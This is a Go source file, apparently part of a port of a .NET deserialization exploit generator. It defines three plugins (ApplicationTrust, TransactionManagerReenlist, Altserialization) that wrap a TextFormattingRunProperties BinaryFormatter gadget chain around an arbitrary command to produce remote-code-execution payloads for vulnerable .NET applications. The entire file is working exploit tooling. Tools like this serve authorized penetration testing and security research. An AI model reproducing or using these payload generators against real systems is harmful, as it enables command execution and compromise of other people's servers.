package plugin

import (
	"encoding/hex"
	"flag"
	"fmt"
	"io"
	"strings"

	"g0serial/internal/escape"
	"g0serial/internal/formatter"
	"g0serial/internal/gadget"
	"g0serial/internal/spec"
)

func init() {
	Register(&ApplicationTrust{})
	Register(&TransactionManagerReenlist{})
	Register(&Altserialization{})
}

// opciones comunes
type commonOpts struct {
	command string
	minify  bool
}

func parseCommon(name string, args []string) (commonOpts, error) {
	var o commonOpts
	fs := flag.NewFlagSet(name, flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.StringVar(&o.command, "c", "", "command")
	fs.StringVar(&o.command, "command", "", "command")
	fs.BoolVar(&o.minify, "minify", false, "minify the payload")
	if err := fs.Parse(args); err != nil {
		return o, err
	}
	if o.command == "" {
		return o, fmt.Errorf("--command is required")
	}
	return o, nil
}

// tfrp binario
func tfrpBinaryFormatter(o commonOpts, opts spec.Options) ([]byte, error) {
	g, err := gadget.MustGet("TextFormattingRunProperties")
	if err != nil {
		return nil, err
	}
	pretty := opts
	pretty.Minify = o.minify
	node, err := g.Build(spec.FormatterBinaryFormatter, spec.SplitCommand(o.command, false), pretty)
	if err != nil {
		return nil, err
	}
	f, err := formatter.MustGet("BinaryFormatter")
	if err != nil {
		return nil, err
	}
	return f.Serialize(node, pretty)
}

const miscHelp = `Plugin: %s — %s

Options:
  -c, --command=CMD    command to execute
      --minify         minify the inner payload
`

// hex en Data
type ApplicationTrust struct{}

func (*ApplicationTrust) Name() string { return "ApplicationTrust" }

func (*ApplicationTrust) Description() string {
	return "Generates XML payload for the ApplicationTrust class"
}

func (*ApplicationTrust) Help() string {
	return fmt.Sprintf(miscHelp, "ApplicationTrust", "XML payload for ApplicationTrust")
}

func (p *ApplicationTrust) Build(args []string, opts spec.Options) ([]byte, error) {
	o, err := parseCommon(p.Name(), args)
	if err != nil {
		return nil, err
	}
	inner, err := tfrpBinaryFormatter(o, opts)
	if err != nil {
		return nil, err
	}
	data := strings.ToUpper(hex.EncodeToString(inner))
	payload := `<ApplicationTrust version="1" TrustedToRun="true">
<ExtraInfo Data="` + data + `">
</ExtraInfo>
<!-- the following commented tags can be enabled when needed-->
<!--
<DefaultGrant>
<PolicyStatement version="1">
<PermissionSet class="System.Security.PermissionSet" version="1"/>
</PolicyStatement>
</DefaultGrant>
-->
</ApplicationTrust>
`
	if o.minify {
		payload = escape.MinifyXML(payload)
	}
	return []byte(payload), nil
}

// cinco bytes delante
type TransactionManagerReenlist struct{}

func (*TransactionManagerReenlist) Name() string { return "TransactionManagerReenlist" }

func (*TransactionManagerReenlist) Description() string {
	return "Generates payload for the TransactionManager.Reenlist method"
}

func (*TransactionManagerReenlist) Help() string {
	return fmt.Sprintf(miscHelp, "TransactionManagerReenlist", "payload for TransactionManager.Reenlist")
}

func (p *TransactionManagerReenlist) Build(args []string, opts spec.Options) ([]byte, error) {
	o, err := parseCommon(p.Name(), args)
	if err != nil {
		return nil, err
	}
	inner, err := tfrpBinaryFormatter(o, opts)
	if err != nil {
		return nil, err
	}
	out := make([]byte, 5+len(inner))
	out[0] = 1
	copy(out[5:], inner)
	return out, nil
}

// prefijo
type Altserialization struct{}

func (*Altserialization) Name() string { return "Altserialization" }

func (*Altserialization) Description() string {
	return "Generates payload for HttpStaticObjectsCollection or SessionStateItemCollection"
}

func (*Altserialization) Help() string {
	return `Plugin: Altserialization — HttpStaticObjectsCollection / SessionStateItemCollection

Options:
  -M, --mode=MODE      HttpStaticObjectsCollection (default) | SessionStateItemCollection
  -c, --command=CMD    command to execute
      --minify         minify the inner payload

Note: SessionStateItemCollection requires a live System.Web serializer and is
not available in the native build.
`
}

func (p *Altserialization) Build(args []string, opts spec.Options) ([]byte, error) {
	var mode string
	o, err := parseCommon(p.Name(), args)
	if err != nil {
		return nil, err
	}
	// modo
	fs := flag.NewFlagSet("Altserialization", flag.ContinueOnError)
	fs.SetOutput(io.Discard)
	fs.StringVar(&mode, "M", "HttpStaticObjectsCollection", "mode")
	fs.StringVar(&mode, "mode", "HttpStaticObjectsCollection", "mode")
	fs.StringVar(&o.command, "c", o.command, "command")
	fs.StringVar(&o.command, "command", o.command, "command")
	if err := fs.Parse(args); err != nil {
		return nil, err
	}
	if strings.EqualFold(mode, "SessionStateItemCollection") {
		return nil, fmt.Errorf("SessionStateItemCollection mode is not available in the native build")
	}
	inner, err := tfrpBinaryFormatter(o, opts)
	if err != nil {
		return nil, err
	}
	out := make([]byte, 7+len(inner))
	out[0] = 1  // ReadInt32
	out[5] = 1  // ReadBoolean
	out[6] = 20 // ReadByte: tipo que se deserializará
	copy(out[7:], inner)
	return out, nil
}
